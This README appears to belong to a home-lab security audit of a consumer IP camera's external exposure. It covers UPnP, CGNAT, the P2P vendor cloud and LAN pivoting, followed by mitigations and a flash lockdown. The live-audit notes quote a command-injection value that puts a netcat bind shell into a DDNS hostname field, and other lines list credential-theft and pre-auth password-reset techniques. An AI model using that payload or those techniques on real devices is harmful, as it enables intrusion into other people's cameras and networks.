# wan/ - EXTERNAL access audit for the camera

The question this directory answers: **can someone outside my network reach
the cam, or use the cam to get into my internet/LAN?**

## How to run

```bash
python3 wan/wan_audit.py            # full audit
```

Runs everything testable even with the cam offline (UPnP/router, public IP,
CGNAT, IPv6). With the cam online it also pulls the live WAN config via DVRIP
and its `netstat` via RCE.

## External access vectors (X6S-WEQ-H threat model)

| # | Vector | State in this network (audit) | Risk |
|---|--------|-------------------|------|
| 1 | **UPnP port-forward** | `NetWork.Upnp.Enable=false` on cam + router does not answer SSDP | **Low** |
| 2 | **Manual router port-forward** | depends on router config - check UI (hairpin: 80/554/34567/8899/9527/9530 closed on the public IP) | variable |
| 3 | **CGNAT (v4)** | **NOT CGNAT**: routable public v4 -> manual forward would really expose | **medium** |
| 4 | **P2P / XMEye cloud** (classic vector) | `Nat.NatEnable=true` -> confirmed live: cam with `:6510 ESTABLISHED` (XM/Huawei Cloud registrar). AuthCode=serial - anyone with UID+password watches the stream from anywhere | **HIGH** (containment did not survive reboot, fixed by flash lockdown) |
| 5 | **Global IPv6** | link has a global /64; XM cam is v4-only, but LAN hosts with v6 depend on the router v6 firewall | info |
| 6 | **Compromised cam = LAN pivot** | already proven: root RCE, WiFi pass in plaintext, writable `resolv.conf`, busybox tools | **high** if vectors 1/2/4 open inbound |

## What an outsider would need

- **Watch your video remotely**: device UID (= serial, leaks pre-auth via
  UDP discovery + `GetDevInfo`) + account password. The ICSee app resolves
  the path via XM cloud - the cloud authenticates the *cam* by serial
  (AuthCode) and the *app* by password. No port-forward needed.
- **Enter the LAN through the cam**: one of its services exposed on the WAN
  (554/34567/8899) -> known vulns -> RCE -> internal network. Or via
  compromised XM cloud (the P2P channel **does not validate TLS cert** -
  on-path MITM injects commands).

## Applicable mitigations

1. Keep the cam contained (vendor cloud dead) - `cam lockdown` writes it to flash.
2. Confirm on the router: no manual port-forward to the cam IP.
3. If the ICSee app is used remotely again: strong password (the UID is
   semi-public: serial shows up on UDP discovery + pre-auth `GetDevInfo`).
4. Block cam outbound on the router (it needs no internet - NTP/upgrade/cloud
   are not required for local use).
5. VLAN/guest SSID for IoT if the router supports it.
6. Turn off `PMS`/`OnlineUpgrade` on the cam (`NetWork.PMS.Enable=false`) -
   reduces beaconing and remote-upgrade surface.
7. `NetIPFilter` exists but is off - can be enabled as a LAN-only whitelist.

## Notes from the live audit (cam online)

- **Vendor cloud was ACTIVE**: `:6510 ESTABLISHED` - the cam was registered
  on real P2P. Earlier containment was runtime-only: `resolv.conf` came back
  with the LAN DNS + `8.8.8.8` (which resolves the real domain) and `Nat.Addr`
  showed `secu100.net` again. Re-isolating = flash lockdown (`cam lockdown`)
  or blocking outbound on the router.
- **Residual DMA junk**: `NetWork.NetDDNS[0]` (CN99) carried
  `HostName="TestCam;busybox nc -l -p 4321 -e /bin/sh"` + `Enable:true` -
  dormant command-injection payload (port 4321 closed, no nc process).
  Fixed by rewriting HostName/Enable via flash JSON.
- **Confirmed listeners**: 80, 554, 8899, 34567, 127.0.0.1:23000, 4444
  (tokened shell planted by keepalive).
- `OnlineUpgrade.Enable` shows **false** live (was true in the earlier export).

## Related documented findings

- `RandomAcc` broadcast -> admin credential via AES derived from serial+hour
  (anyone on the LAN). `access/randomacc.py` reproduces it with no deps.
- `resetpwd.cgi` pre-auth (:80/:8899, LAN only) -> rewrites admin password.
- ONVIF boot-race `admin:blank` ~1s post-boot (:8899).
- P2P TLS without cert validation -> MITM + FakeCloud - novel, 2026-09.

## Applied LOCKDOWN - cloud dead and persisted

- `cam lockdown` edited `Json/NetWork` on flash: `NatEnable=false`,
  `PMS=false`, `OnlineUpgrade=false`, `NetDDNS[0]` cleaned (nc residue
  removed), `NetDNS` both `127.0.0.1` + `resolv.conf` blackhole.
- Verified post-restart: **zero external connections**. App on LAN still ok.
- Technical detail: CONFIG_SET did not persist (deferred save died on
  `killall -9 Sofia`) - the fix was writing the gzipped JSON straight to flash.
- Revert if remote app is ever wanted back: `cam lockdown --undo`.
- Pentest residue removed from `/mnt/mtd/Config` (passwd_dump, pwned...).
